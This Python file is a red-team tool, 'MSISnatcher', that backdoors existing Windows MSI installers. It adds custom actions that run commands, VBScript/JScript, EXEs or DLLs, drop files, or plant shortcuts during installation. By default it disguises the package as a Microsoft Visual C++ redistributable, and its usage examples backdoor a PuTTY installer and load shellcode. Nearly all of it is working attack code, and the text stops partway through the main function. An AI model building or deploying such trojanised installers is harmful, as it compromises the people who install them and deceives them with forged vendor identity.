#!/usr/bin/python3

from __future__ import annotations

import argparse
import atexit
import fnmatch
import msilib
import msilib.schema
import os
import random
import re
import shutil
import string
import sys
import textwrap
import uuid
from tempfile import mktemp
from typing import ClassVar

import colorama
import pefile

options = {
    "debug": False,
    "verbose": False,
}

try:
    colorama.init()
except Exception:  # noqa: BLE001, S110
    pass


class Logger:
    colors_map: ClassVar[dict[str, str]] = {
        "red": colorama.Fore.RED,
        "green": colorama.Fore.GREEN,
        "yellow": colorama.Fore.YELLOW,
        "blue": colorama.Fore.BLUE,
        "magenta": colorama.Fore.MAGENTA,
        "cyan": colorama.Fore.CYAN,
        "white": colorama.Fore.WHITE,
        "grey": colorama.Fore.WHITE,
        "reset": colorama.Style.RESET_ALL,
    }

    @staticmethod
    def colorize(txt, col):
        if not isinstance(txt, str):
            txt = str(txt)
        if col not in Logger.colors_map or options.get("nocolor", False):
            return txt
        return Logger.colors_map[col] + txt + Logger.colors_map["reset"]

    @staticmethod
    def stripColors(txt):
        ansi_escape = re.compile(r"\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])")
        result = ansi_escape.sub("", txt)
        return result

    @staticmethod
    def fatal(txt):
        Logger.text("[!] " + txt, color="red")
        sys.exit(1)

    @staticmethod
    def info(txt):
        Logger.text("[.] " + txt, color="yellow")

    @staticmethod
    def err(txt):
        Logger.text("[-] " + txt, color="red")

    @staticmethod
    def ok(txt):
        Logger.text("[+] " + txt, color="green")

    @staticmethod
    def verbose(txt):
        if options.get("verbose", False):
            Logger.text("[>] " + txt, color="cyan")

    @staticmethod
    def dbg(txt):
        if options.get("debug", False):
            Logger.text("[dbg] " + txt, color="magenta")

    @staticmethod
    def text(txt, color="none"):
        if color != "none":
            txt = Logger.colorize(txt, color)

        if not options.get("quiet", False):
            print(txt)


#
# ============================================================================
#

obscure_symbols = False
fileSequence = 0


def getRandomId(lengthFrom, lengthTo):
    if lengthTo == 0:
        if lengthFrom == 5:
            lengthFrom = 1
            lengthTo = 15
        else:
            lengthTo = lengthFrom
            lengthFrom = 1

    alphabet = string.ascii_letters

    if obscure_symbols:
        alphabet = list(set(range(1, 255)) - set(string.printable))

    return "".join(random.choice(alphabet) for x in range(random.randint(lengthFrom, lengthTo)))


def make_id(name):
    identifier_chars = string.ascii_letters + string.digits + "._"
    name = "".join(c if c in identifier_chars else "_" for c in name)
    if name[0] in string.digits + ".":
        name = "_" + name
    return name


class MyFeature(msilib.Feature):
    def __init__(
        self,
        db,
        id,
        title,
        desc,
        display,
        level=1,
        parent=None,
        directory=None,
        attributes=0,
    ):
        self.id = id
        if parent:
            parent = parent.id


class MyDirectory(msilib.Directory):
    # def __init__(self, db, cab, basedir, physical, _logical, default, componentflags=None):
    #     super(MyDirectory, self).__init__(db, cab, basedir, physical, _logical, default, componentflags)

    def __init__(self, db, cab, basedir, physical, _logical, default, componentflags=None):
        _logical = make_id(_logical)
        logical = _logical
        self.db = db
        self.cab = cab
        self.basedir = basedir
        self.physical = physical
        self.logical = logical
        self.component = None
        self.short_names = set()
        self.ids = set()
        self.keyfiles = {}
        self.componentflags = componentflags
        if basedir:
            self.absolute = os.path.join(basedir.absolute, physical)
        else:
            self.absolute = physical
        # add_data(db, "Directory", [(logical, blogical, default)])

    def add_file(self, file, src=None, version=None, language=None):
        global fileSequence
        if not self.component:
            feature = getattr(msilib, "current_feature", None)
            if feature is None:
                import pymsilib

                feature = getattr(pymsilib, "current_feature", None)
            self.start_component(self.logical, feature, 0)
        if not src:
            src = file
            file = os.path.basename(file)
        absolute = os.path.join(self.absolute, src)
        assert not re.search(r'[\?|><:/*]"', file)  # restrictions on long names
        if file in self.keyfiles:
            logical = self.keyfiles[file]
        else:
            logical = None
        _sequence, logical = self.cab.append(absolute, file, logical)
        assert logical not in self.ids
        self.ids.add(logical)
        short = self.make_short(file)
        full = f"{short}|{file}"
        filesize = os.stat(absolute).st_size
        attributes = 512
        fileSequence += 1
        msilib.add_data(
            self.db,
            "File",
            [
                (
                    logical,
                    self.component,
                    full,
                    filesize,
                    version,
                    language,
                    attributes,
                    fileSequence,
                )
            ],
        )
        return logical

    def glob(self, pattern, exclude=None):
        try:
            files = os.listdir(self.absolute)
        except OSError:
            return []
        if pattern[:1] != ".":
            files = (f for f in files if f[0] != ".")
        files = fnmatch.filter(files, pattern)
        for f in files:
            if exclude and f in exclude:
                continue
            self.add_file(f)
        return files


class MSISnatcher:
    #
    # https://learn.microsoft.com/pl-pl/windows/win32/msi/custom-action-return-processing-options?redirectedfrom=MSDN
    # https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-execution-scheduling-options
    # https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-in-script-execution-options
    # https://learn.microsoft.com/en-us/windows/win32/msi/summary-list-of-all-custom-action-types
    #

    CustomActionTypes: ClassVar[dict[str, int]] = {
        "execute": 1250,  # deferred, impersonate
        #'execute' : 3298,   # deferred, no impersonate
        #'execute' : 226,   # immediate, impersonate
        "vbscript": 1126,
        "vbscript-backdoor": 70,
        #'vbscript' : 102,
        "jscript": 1125,
        "jscript-backdoor": 69,
        #'jscript' : 101,
        "run-exe": 1218,
        #'run-exe' : 194,
        "dotnet": 65,
        "run-dll": 65,
        "run-dropped-file": 1746,
        "set-directory": 51,
    }

    DefaultCustomActionCondition = "NOT REMOVE"
    DefaultCustomActionSource = "INSTALLDIR"

    defaults: ClassVar[dict[str, str]] = {
        "name": "Microsoft Visual C++ 2013 Redistributable (64)",
        "manufacturer": "Microsoft Corporation",
        "app_version": "12.0.0.0",
        "guid": str(uuid.uuid4()).upper(),
    }

    def __init__(self, options):
        self.options = options
        self.dbobject = None
        self.availableSequenceNumbers = []
        self.availableCostInitializeSequenceNumbers = []
        self.availableSequenceNumbersDirectory = []

        self.param1 = ""
        self.param2 = ""
        self.param3 = ""
        self.param4 = ""
        self.param5 = ""

        self.recordsToAdd = {}

    @staticmethod
    def isValidPE(path):
        pe = None
        try:
            pe = pefile.PE(path)
            pe.close()
            return True
        except pefile.PEFormatError:
            return False
        finally:
            if pe:
                pe.close()

    @staticmethod
    def isDotNetExecutable(path):
        if not MSISnatcher.isValidPE(path):
            return False

        pe = None
        try:
            pe = pefile.PE(path)
            idx = pefile.DIRECTORY_ENTRY["IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR"]

            dir_entry = pe.OPTIONAL_HEADER.DATA_DIRECTORY[idx]

            if dir_entry.VirtualAddress != 0 and dir_entry.Size > 0:
                return True

        finally:
            if pe:
                pe.close()

        return False

    def open(self, outfile):
        self.outfile = outfile
        # Logger.info('Backdooring existing MSI database...')

        self.dbobject = msilib.OpenDatabase(self.outfile, msilib.MSIDBOPEN_TRANSACT)

        self.availableSequenceNumbers = self.collectAvailableSequenceNumbers(
            "InstallExecuteSequence",
            "InstallInitialize",
            "InstallFinalize",
        )

        self.availableCostInitializeSequenceNumbers = self.collectAvailableSequenceNumbers(
            "InstallExecuteSequence",
            "CostInitialize",
            "FileCost",
        )

    def close(self, commit=True):
        if self.dbobject is not None:
            if commit:
                self.dbobject.Commit()
            self.dbobject.Close()
            self.dbobject = None

    @staticmethod
    def getRandomString(lengthFrom=5, lengthTo=0):
        if lengthTo == 0:
            if lengthFrom == 5:
                lengthFrom = 1
                lengthTo = 15
            else:
                lengthTo = lengthFrom
                lengthFrom = 1

        return "".join(random.choice(string.ascii_letters) for x in range(random.randint(lengthFrom, lengthTo)))

    def generate(self, attack, outfile):
        try:
            ret = self.generateWorker(attack, outfile)
            return ret

        except Exception as e:
            if os.path.isfile(outfile):
                if self.dbobject is not None:
                    self.dbobject.Close()
                    self.dbobject = None

                os.remove(outfile)
                Logger.dbg("Had to remove faulty output database.")

            if self.options["debug"]:
                raise
            else:
                Logger.err(f"Could not produce output MSI. Enable --debug to learn more. Exception: {e}")

            return False

        finally:
            if self.dbobject is not None:
                self.dbobject.Commit()
                self.dbobject.Close()
                self.dbobject = None

                Logger.dbg("Commited database and cleanly closed it.")

    def generateWorker(self, attack, outfile):
        attackNode = None

        self.attack = attack
        self.outfile = outfile
        self.backdoorMode = False

        self.param1 = self.options.get("param1", "")
        self.param2 = self.options.get("param2", "")
        self.param3 = self.options.get("param3", "")
        self.param4 = self.options.get("param4", "")
        self.param5 = self.options.get("param5", "")

        for k, v in MSISnatcher.SupportedMSIAttacks.items():
            if k.lower() == attack:
                attackNode = v
                break

        if not attackNode:
            Logger.fatal(f'Could not find specified attack named: "{attack}"')

        try:
            attackNode["handler"](self)

        except KeyboardInterrupt:
            Logger.fatal("User interrupted MSI generation!\n")

        self.insertRecords()

        return os.path.isfile(outfile)

    def insertRecords(self):
        assert self.dbobject is not None, "Database is not opened"
        count = 0

        for k, v in self.recordsToAdd.items():
            s = ""
            for n, a in enumerate(v):
                s += f"\nRECORD ({n})\n"

                if k == "InstallExecuteSequence":
                    s += f"""
    Action    = {a[0]}
    Condition = {a[1]}
    Sequence  = {a[2]}
"""

                elif k == "Binary":
                    s += f'''
    Name    = {a[0]}
    Data    = binary data fetched from: "{a[1]}"
'''
                elif k == "CustomAction":
                    c = ""
                    if len(a[3]) > 512:
                        c = "..."

                    s += f"""
    ID           = {a[0]}
    Type         = {a[1]}
    Source       = {a[2]}
    Target       = {a[3][:512]} {c}
    ExtendedType = {a[4]}
"""
                elif k == "Component":
                    s += f"""
    Component   = {a[0]}
    ComponentId = {a[1]}
    Directory   = {a[2]}
    Attributes  = {a[3]}
    Condition   = {a[4]}
    KeyPath     = {a[5]}
"""
                elif k == "File":
                    s += f"""
    File       = {a[0]}
    Component  = {a[1]}
    FileName   = {a[2]}
    FileSize   = {a[3]}
    Version    = {a[4]}
    Language   = {a[5]}
    Attributes = {a[6]}
    Sequence   = {a[7]}
"""
                elif k == "Shortcut":
                    s += f"""
    Shortcut    = {a[0]}
    Directory   = {a[1]}
    Name        = {a[2]}
    Component   = {a[3]}
    Target      = {a[4]}
    Arguments   = {a[5] if len(a) > 5 else ""}
"""
                elif k == "Registry":
                    s += f"""
    Registry  = {a[0]}
    Root      = {a[1]}
    Key       = {a[2]}
    Name      = {a[3]}
    Value     = {a[4]}
    Component = {a[5]}
"""
                elif k == "Directory":
                    s += f"""
    Directory        = {a[0]}
    Directory_Parent = {a[1]}
    DefaultDir       = {a[2]}
"""
                else:
                    for b in a:
                        s += f"\t{b}\n"

            g = ""
            if len(v) > 0:
                g = "s"

            Logger.info(f"Adding {len(v)} record{g} to {k} table...")
            Logger.dbg(s.lstrip())

            if k == "Binary":
                newv = []

                for i in range(len(v)):
                    n = [v[i][0], msilib.Binary(v[i][1])]
                    newv.append(n)
                v = newv

            try:
                msilib.add_data(self.dbobject, k, v)
            except AssertionError:
                if k == "CustomAction":
                    vnew = []
                    for a in v:
                        vnew.append(a[:-1])
                    msilib.add_data(self.dbobject, k, vnew)
                elif k == "Shortcut":
                    ncols = self._getColumnCount(k)
                    if ncols is not None:
                        vnew = []
                        for a in v:
                            row = list(a)
                            while len(row) < ncols:
                                row.append(None)
                            vnew.append(tuple(row[:ncols]))
                        msilib.add_data(self.dbobject, k, vnew)
                    else:
                        raise
                else:
                    raise

            count += 1

        Logger.text(f"[+] Inserted {count} backdoor table entries.")

    def collectEntries(self, table, dontSort=False):
        assert self.dbobject is not None, "Database is not opened"
        entries = []

        view = self.dbobject.OpenView(f"SELECT * FROM {table}")
        view.Execute(None)

        count = view.GetColumnInfo(msilib.MSICOLINFO_TYPES)
        types = []

        for i in range(1, count.GetFieldCount() + 1):
            t = count.GetString(i)

            if t.startswith(("l", "S", "s", "L")):
                types.append("str")
            elif t.startswith(("i", "I")):
                types.append("int")
            else:
                Logger.dbg(f"Unsupported column type: table {table}, column: {i}. Type: {t}")
                types.append("?")

        while True:
            r = view.Fetch()
            if not r:
                break

            rec = []

            for i in range(1, count.GetFieldCount() + 1):
                val = None

                if types[i - 1] == "str":
                    val = r.GetString(i)
                elif types[i - 1] == "int":
                    val = r.GetInteger(i)

                rec.append(val)

            entries.append(rec)

        view.Close()

        tablesSortedColumn = {
            "InstallExecuteSequence": 2,
            "InstallUISequence": 2,
            "File": 7,
            "Feature": 4,
            "Media": 0,
        }

        if not dontSort and table in tablesSortedColumn:
            entries = sorted(entries, key=lambda x: x[tablesSortedColumn[table]])

        Logger.dbg(f"Collected {len(entries)} entries from {table} ...")
        return entries

    def collectAvailableSequenceNumbers(self, table, fromStr, toStr):
        entries = self.collectEntries(table)

        fromNum = -1
        toNum = -1
        sequenceNumbers = set()
        availableSequenceNumbers = []

        for entry in entries:
            action = entry[0]
            sequence = entry[2]

            if action.lower() == toStr.lower():
                toNum = int(sequence)

            elif action.lower() == fromStr.lower():
                fromNum = int(sequence)

            sequenceNumbers.add(sequence)

        takenNumbers = set()

        num = toNum - 1
        while num > fromNum:
            if num in takenNumbers:
                num -= 1
                continue

            availableSequenceNumbers.append(num)
            num -= 1

        # availableSequenceNumbers.reverse()
        return availableSequenceNumbers

    def addRecords(self, table, record):
        if table not in self.recordsToAdd:
            self.recordsToAdd[table] = []

        self.recordsToAdd[table].append(tuple(record))

    def addCustomAction(self, caId, actionType, source, target, condition=DefaultCustomActionCondition):
        ca = [
            caId,  # Action
            actionType,  # Type
            source,  # Source
            target,  # Target
            "",  # ExtendedType
        ]
        execSeq = [
            caId,  # Action
            condition,  # Condition
            self.availableSequenceNumbers.pop(0),  # Sequence
        ]

        self.addRecords("CustomAction", ca)
        self.addRecords("InstallExecuteSequence", execSeq)

    def addBinary(self, binaryKey, filePath):
        self.addRecords("Binary", (binaryKey, filePath))

    def onExecute(self):
        caId = MSISnatcher.getRandomString(6, 12)

        if len(self.param1) == 0:
            Logger.fatal('You need to specify -1/--param1 for "execute" attack!')

        self.addCustomAction(caId, MSISnatcher.CustomActionTypes["execute"], "TARGETDIR", self.param1)

        return True

    def addNewCAB(self, cab, diskId, lastSequence=0):
        if lastSequence == 0:
            lastSequence = cab.index

        filename = mktemp()
        os.path.dirname(filename)
        msilib.FCICreate(filename, cab.files)
        msilib.add_data(
            self.dbobject,
            "Media",
            [(diskId, lastSequence, None, "#" + cab.name, None, None)],
        )

        try:
            Logger.info("Streaming CAB component into MSI database...")
            msilib.add_stream(self.dbobject, cab.name, filename)

        except Exception as e:  # noqa: BLE001
            Logger.fatal(f"Could not add a new stream into _Streams table! Exception: {e}")

        os.unlink(filename)
        self.dbobject.Commit()
        Logger.text("[.] Inserted a new CAB stream with input files into backdoored MSI :-)")

    def addFileToMSI(self, path, outputDir=DefaultCustomActionSource, cabName=""):
        global fileSequence

        if len(cabName) == 0:
            cabName = MSISnatcher.getRandomString(5, 15)

        componentName = MSISnatcher.getRandomString(5, 15)

        try:
            cab = msilib.CAB(cabName)
            Logger.info("Looking for which MSI Feature to backdoor...")

            features = self.collectEntries("Feature")
            medias = self.collectEntries("Media")
            files = self.collectEntries("File")
            featureComponents = self.collectEntries("FeatureComponents")
            directories = self.collectEntries("Directory")
            components = self.collectEntries("Component")

            feature = None
            dirName = None
            fileSequence = files[-1][-1]

            if len(files) > 0:
                component = componentName = files[0][1]
                componentName += "1"
                for featComp in featureComponents:
                    if feature is not None:
                        break
                    if featComp[1] == component:
                        for feat in features:
                            if feat[0] == featComp[0]:
                                feature = MyFeature(
                                    self.dbobject,
                                    id=feat[0],
                                    parent=feat[1],
                                    title=feat[2],
                                    desc=feat[3],
                                    display=feat[4],
                                    level=feat[5],
                                    directory=feat[6],
                                    attributes=feat[7],
                                )

                                Logger.dbg(f"Snatching existing Feature: {feat[0]}")

                                for c in components:
                                    if c[0] == component:
                                        dirName = c[2]
                                        Logger.dbg(f"Snatching existing Directory {dirName} from Component {component}")
                                        break
                                break

            if feature is None:
                fid = getRandomId(5, 15)
                Logger.info(f"Will create a new Feature: {fid}")
                feature = msilib.Feature(
                    db=self.dbobject,
                    id=fid,
                    parent="",
                    title="",
                    desc="",
                    display=0,
                    level=features[-1][5] + 1,
                    attributes=0,
                )

            feature.set_current()
            Logger.info(f'Adding files to Feature "{feature.id}" and Directory "{dirName}"')

            if dirName is None:
                dirName = componentName

            physical = path
            if os.path.isfile(path):
                physical = os.path.dirname(path)

            dirExist = False
            dirn = None

            for dirb in directories:
                if dirb[0] == dirName:
                    dirExist = True

                    Logger.info(f"Will reuse directory {outputDir}")
                    dirn = MyDirectory(self.dbobject, cab, None, physical, dirName, "SourceDir")
                    break

            if not dirExist:
                Logger.info(f"Will create a new directory {outputDir}")
                dirn = MyDirectory(self.dbobject, cab, None, physical, dirName, "SourceDir")

            Logger.text("[+] Adding files into a new CAB component...")

            if os.path.isfile(path):
                dirn.add_file(os.path.basename(path))
            else:
                dirn.glob("**/**")

            os.path.abspath(os.path.dirname(path))

            diskId = medias[-1][0] + 1
            Logger.info(f'Backdoored MSI will contain a new {diskId}. CAB named "{cabName}" .')

            self.addNewCAB(cab, diskId, fileSequence)

        except Exception as e:
            if self.options.get("debug", False):
                raise

            Logger.fatal(f"Could not add file to MSI (via new CAB method): {e}")

    def onRunExe(self):
        if len(self.param1) == 0:
            Logger.fatal("This attack requires --param1 to point to EXE file to become loaded by MSI installer.")

        if not self.param1.lower().endswith(".exe"):
            Logger.fatal(
                "This attack requires --param1 to specify path to .EXE file to be launched! Make sure it ends with .exe"
            )

        self.param1 = os.path.abspath(os.path.normpath(self.param1))

        caId = MSISnatcher.getRandomString(6, 12)
        binaryKey = MSISnatcher.getRandomString(6, 12)

        self.addBinary(binaryKey, self.param1)

        self.addCustomAction(caId, MSISnatcher.CustomActionTypes["run-exe"], binaryKey, "")

    def onScript(self):
        if len(self.param1) == 0:
            Logger.fatal("This attack requires --param1 to point to VBScript/JScript file to be run by MSI installer.")

        self.param1 = os.path.abspath(os.path.normpath(self.param1))

        if not (
            self.param1.lower().endswith(".vbs")
            or self.param1.lower().endswith(".js")
            or self.param1.lower().endswith(".jse")
            or self.param1.lower().endswith(".vbe")
        ):
            Logger.fatal(
                "--param1 must point to VBScript/JScript script file! Make sure extension checks out (.vbs, .js)."
            )

        if len(self.param2) == 0:
            Logger.fatal(
                "This attack requires --param2 specifying name of the function defined in input script to be invoked during installation."
            )

        scriptContents = ""
        with open(self.param1, "rb") as f:
            scriptContents = f.read()

        if self.param1.lower().endswith(".jse") or self.param1.lower().endswith(".vbe"):
            msg = "Encoded VBScript/JScript (.vbe/.jse) are not supported by MSI format!"

            if not all(c in string.printable for c in scriptContents):
                Logger.fatal(msg)
            else:
                Logger.err("WARNING! " + msg)

        scriptType = "vbscript"
        scriptFunc = self.param2

        if scriptFunc.encode() not in scriptContents:
            Logger.fatal(
                f'Could not find function named --param2 "{scriptFunc}" in input script! Make sure that you specified its name properly.'
            )

        if self.param1.lower().endswith(".js") or self.param1.lower().endswith(".jse"):
            scriptType = "jscript"

        caId = MSISnatcher.getRandomString(6, 12)
        binaryKey = MSISnatcher.getRandomString(6, 12)

        self.addBinary(binaryKey, self.param1)

        typeName = scriptType.lower() + "-backdoor"

        self.addCustomAction(caId, MSISnatcher.CustomActionTypes[typeName], binaryKey, scriptFunc)

    def onFileDropper(self):
        if len(self.param1) == 0:
            Logger.fatal("This attack requires --param1 to point to file(s)/directory to bundle into MSI installer.")

        self.param1 = os.path.abspath(os.path.normpath(self.param1))

        targetDir = MSISnatcher.DefaultCustomActionSource

        if len(self.param4) > 0:
            targetDir = os.path.abspath(os.path.normpath(self.param4))

        if len(self.param2) == 0 and os.path.isfile(self.param1):
            self.param2 = os.path.basename(self.param1)

        try:
            self.collectEntries("_Streams")
            Logger.text(
                "[+] This MSI is eligible for inserting new files (run-file backdoor attack).",
                color="green",
            )

        except Exception:  # noqa: BLE001
            # raise
            Logger.fatal("""
==============================================================================
Missing _Streams table!

Sorry but currently this script cannot backdoor this MSI file with run-file attack.

Some MSI files contain mangled OLE streams and seemingly miss essential _Streams table.
It was supposed to collect all bundled CABinet files, however since its lacking we're unable to
insert a new CABinet (or even updated one, since its size increased) back into MSI.

Try backdooring different .MSI or changing your attack for instance into: 

py msisnatcher.py dotnet -i legit.msi -1 shellcode.bin evil.msi

==============================================================================
""")

        self.addFileToMSI(
            self.param1,
            targetDir,
        )

        caId = MSISnatcher.getRandomString(6, 12)
        files = self.collectEntries("File")
        fileId = ""

        for f in files:
            if f[0].lower() == self.param2.lower() or f[0].lower() == os.path.basename(self.param2).lower():
                fileId = f[0]

        if fileId == "":
            Logger.fatal("Could not determine FileID of just inserted file! Cannot continue.")

        self.addCustomAction(
            caId,
            MSISnatcher.CustomActionTypes["run-dropped-file"],
            fileId,
            "",
        )

    def onShortcut(self):
        if len(self.param1) == 0:
            Logger.fatal(
                'This attack requires --param1 specifying shortcut Target (e.g. "[SystemFolder]calc.exe" or "[SystemFolder]cmd.exe").'
            )

        shortcutName = self.param2 if len(self.param2) > 0 else "Report-2027"
        arguments = self.param3
        dirProperty = self.param4 if len(self.param4) > 0 else "DesktopFolder"

        compId = MSISnatcher.getRandomString(6, 12)
        scId = MSISnatcher.getRandomString(6, 12)
        regId = MSISnatcher.getRandomString(6, 12)
        rfId = MSISnatcher.getRandomString(6, 12)
        guid = "{" + str(uuid.uuid4()).upper() + "}"
        regKey = "Software\\" + MSISnatcher.getRandomString(5, 10)

        if not self._hasDirectory(dirProperty):
            parentDir = "TARGETDIR"
            self.addRecords("Directory", (dirProperty, parentDir, "."))
            Logger.info(f"Added Directory entry: {dirProperty}")

        features = self.collectEntries("Feature")
        if len(features) == 0:
            Logger.fatal("Target MSI has no Feature table entries to attach the shortcut component to.")
        feature = features[0][0]
        Logger.info(f'Attaching shortcut to Feature "{feature}"')

        self.addRecords("Component", (compId, guid, dirProperty, 4, "", regId))
        self.addRecords("Registry", (regId, 2, regKey, "Installed", "#1", compId))
        self.addRecords("FeatureComponents", (feature, compId))
        self.addRecords("RemoveFile", (rfId, compId, f"{shortcutName}.lnk", dirProperty, 2))

        scRow = [
            scId,
            dirProperty,
            shortcutName,
            compId,
            self.param1,
            arguments,
            "",
            0,
            "",
            0,
            1,
            "",
        ]
        ncols = self._getColumnCount("Shortcut")
        if ncols is not None:
            while len(scRow) < ncols:
                scRow.append(None)
            scRow = scRow[:ncols]
        self.addRecords("Shortcut", tuple(scRow))

        Logger.text(f'[+] Shortcut "{shortcutName}" -> {self.param1} will be dropped to {dirProperty}')
        return True

    def _hasDirectory(self, dirId):
        try:
            view = self.dbobject.OpenView(f"SELECT Directory FROM Directory WHERE Directory = '{dirId}'")
            view.Execute(None)
            rec = view.Fetch()
            view.Close()
            return rec is not None
        except Exception:  # noqa: BLE001
            return False

    def _getColumnCount(self, table):
        try:
            view = self.dbobject.OpenView(f"SELECT * FROM `{table}`")
            view.Execute(None)
            info = view.GetColumnInfo(msilib.MSICOLINFO_NAMES)
            n = info.GetFieldCount()
            view.Close()
            return n
        except Exception:  # noqa: BLE001
            return None

    def onDllEntry(self):
        if len(self.param1) == 0 or not os.path.isfile(self.param1):
            Logger.fatal("This attack requires --param1 to point to DLL file to become loaded by MSI installer.")

        if len(self.param2) == 0:
            Logger.fatal("This attack requires --param2 specifying DLL's Export name to call during installation.")

        caId = MSISnatcher.getRandomString(6, 12)
        binaryKey = MSISnatcher.getRandomString(6, 12)

        if not MSISnatcher.isValidPE(self.param1):
            Logger.fatal("This attack requires --param1 to point to a valid PE DLL file!")

        if self.attack == "dotnet" and MSISnatcher.isDotNetExecutable(self.param1):
            Logger.fatal(f"""Native PE DLL required - not .NET DLL!

    This attack requires --param1 to point to a valid native PE DLL file, it cannot be .NET DLL.
    If you wish to turn your .NET DLL into native DLL compatible with MSI format, use this command:

        cmd> wix\\MakeSfxCA.exe {os.path.basename(self.param1)} sfxca.dll native-{os.path.basename(self.param1)} Microsoft.Deployment.WindowsInstaller.dll

    and then use --param1 native-{os.path.basename(self.param1)}
""")

        self.addBinary(binaryKey, self.param1)
        self.addCustomAction(caId, MSISnatcher.CustomActionTypes["run-dll"], binaryKey, self.param2)

    SupportedMSIAttacks: ClassVar[dict] = {
        "drop-files": {
            "description": "Save file(s) to system with option to run them after install.",
            "parameters": (
                "Path to file(s)/directory to be bundled into MSI and later dropped onto infected system.",
                "(optional) Run file #1 after installation. If neither --param2 nor --param4 are used, MSI will run file from --param1 ",
                "(optional) Command line parameters for file #1",
                '(optional) Target directory where to drop file. Can be: --param4 "C:\\Users\\Public" or --param4 "%LOCALAPPDATA%" or --param4 TARGETDIR (default)',
            ),
            "handler": onFileDropper,
        },
        "execute": {
            "description": "Run specified system command(s).",
            "parameters": ("Command #1 to run",),
            "handler": onExecute,
        },
        "script": {
            "description": "Run VBScript/JScript inside of msiexec.exe right after installation via CustomAction.",
            "parameters": (
                "Path to VBscript/JScript file to execute",
                "Function name defined in script to be invoked.",
            ),
            "handler": onScript,
        },
        "run-exe": {
            "description": "Run Executable that will be extracted to C:\\Windows\\Installer\\RANDOM.tmp and run by services.exe -> msiexec.exe ",
            "parameters": (
                "Path to executable to launched.",
                "(optional) Command line parameters for executable",
            ),
            "handler": onRunExe,
        },
        "load-dll": {
            "description": "Loads DLL into msiexec.exe during install via CustomAction DllEntry.",
            "parameters": (
                "Path to DLL file to load",
                "DLL Export function name",
            ),
            "handler": onDllEntry,
        },
        "dotnet": {
            "description": "Loads .NET DLL into msiexec.exe during install via CustomAction DllEntry (its the same action as load-dll).",
            "parameters": (
                "Path to DLL file to load",
                "DLL Export (adnotated) function name",
            ),
            "handler": onDllEntry,
        },
        "shortcut": {
            "description": "Drops a .lnk shortcut (e.g. on Desktop) via Shortcut table entry. No CAB or _Streams needed -- works via MST transforms.",
            "parameters": (
                'Shortcut Target (e.g. "[SystemFolder]calc.exe" or "[SystemFolder]cmd.exe")',
                "(optional) Shortcut display name (default: Report-2027)",
                "(optional) Command-line arguments for the shortcut target",
                "(optional) Directory property for shortcut location (default: DesktopFolder)",
            ),
            "handler": onShortcut,
        },
    }


def getoptions():
    attacks = ""

    for num, (attackName, attackNode) in enumerate(MSISnatcher.SupportedMSIAttacks.items(), 1):
        desc = attackNode["description"]

        attacks += f"  {num:2d}. {Logger.colorize(attackName, 'green'):20s}\n\n"
        attacks += textwrap.indent(desc.strip(), "\t") + "\n\n"

        if "parameters" in attackNode and len(attackNode["parameters"]) > 0:
            attacks += "\n\tAttack Parameters:\n"
            for pnum, par in enumerate(attackNode["parameters"], 1):
                attacks += f"\t\t{Logger.colorize(f'--param{pnum}', 'yellow')} - {par}\n"
            attacks += "\n"

    epilog = f"""

=====================================================

Supported MSI attacks:

{attacks}

=====================================================

"""

    usage = "\nUsage: msisnatcher.py [options] <attack> <outfile.msi> [params]\n"
    opts = argparse.ArgumentParser(
        usage=usage,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent(epilog),
    )

    attacks = [x.lower() for x in MSISnatcher.SupportedMSIAttacks]

    req = opts.add_argument_group("Required arguments")
    req.add_argument(
        "attack",
        default="",
        help="Specifies MSI attack action to inject. Supported attacks: " + ", ".join(attacks),
    )
    req.add_argument("outfile", help="Output produced/backdoored MSI file.")

    opt = opts.add_argument_group("Options")
    opt.add_argument(
        "-i",
        "--infile",
        default="",
        type=str,
        help="Backdoors input MSI file and saves it to <outfile>",
    )
    opt.add_argument("-v", "--verbose", default=False, action="store_true", help="Verbose mode.")
    opt.add_argument("-d", "--debug", default=False, action="store_true", help="Debug mode.")

    var = opts.add_argument_group("Attack Parameters")
    var.add_argument("-1", "--param1", default="", help="Attack specific #1 parameter")
    var.add_argument("-2", "--param2", default="", help="Attack specific #2 parameter")
    var.add_argument("-3", "--param3", default="", help="Attack specific #3 parameter")
    var.add_argument("-4", "--param4", default="", help="Attack specific #4 parameter")
    var.add_argument("-5", "--param5", default="", help="Attack specific #5 parameter")

    props = opts.add_argument_group("Properties used when creating a new MSI")
    props.add_argument(
        "-n",
        "--name",
        metavar="NAME",
        default=MSISnatcher.defaults["name"],
        help='Specifies application name. Default: "Microsoft Visual C++ 2013 Redistributable (64) - 12.0.RANDOM"',
    )
    props.add_argument(
        "-V",
        "--app-version",
        metavar="VER",
        default=MSISnatcher.defaults["app_version"],
        help='Specifies product version. Default: "12.0.0.0"',
    )
    props.add_argument(
        "-g",
        "--guid",
        default=MSISnatcher.defaults["guid"],
        help="Specifies application GUID. Default: random",
    )
    props.add_argument(
        "-m",
        "--manufacturer",
        metavar="VENDOR",
        default=MSISnatcher.defaults["manufacturer"],
        help='Specifies application manufacturer/vendor/company. Default: "Microsoft Corporation"',
    )

    args = opts.parse_args()

    args.outfile = os.path.abspath(os.path.normpath(args.outfile))

    if len(args.infile) > 0:
        args.infile = os.path.abspath(os.path.normpath(args.infile))

        if not os.path.isdir(os.path.dirname(args.infile)):
            Logger.fatal("Directory pointed by --infile does not exist!")
        if not os.path.isfile(args.infile):
            Logger.fatal("--infile does not exist!")

    dirname = os.path.dirname(args.outfile)
    if not os.path.isdir(dirname):
        Logger.fatal(f"Directory pointed in --outfile does not exist: {dirname}")

    options.update(vars(args))
    return args


def banner():
    return """
    :: MSISnatcher - Your MSI backdooring companion
    A script that backdoors input MSI installers with malicious records intended to run code
    during install. To be used by legitimate Red Teams.

"""


def main():
    args = getoptions()
    if not args:
        return False

    Logger.text(banner())

    if len(args.infile) == 0:
        Logger.fatal("""New database creation is not yet supported!

    Currently this script can only backdoor existing MSI databases. 

    Run it like so:

        cmd> py msisnatcher.py -i <backdoor.msi> <attack> [params] <output.msi>

    Example:

        cmd> py msisnatcher.py -i putty-0.67-installer.msi execute -1 calc putty-backdoored.msi

""")

    msir = MSISnatcher(options)

    if os.path.isfile(args.outfile):
        os.remove(args.outfile)

    shutil.copy(args.infile, args.outfile)

    msir.open(args.outfile)
    result = msir.generate(args.attack, args.outfile)

    msir.close()

    if not result:
        w = "generate"
        if len(args.infile) > 0:
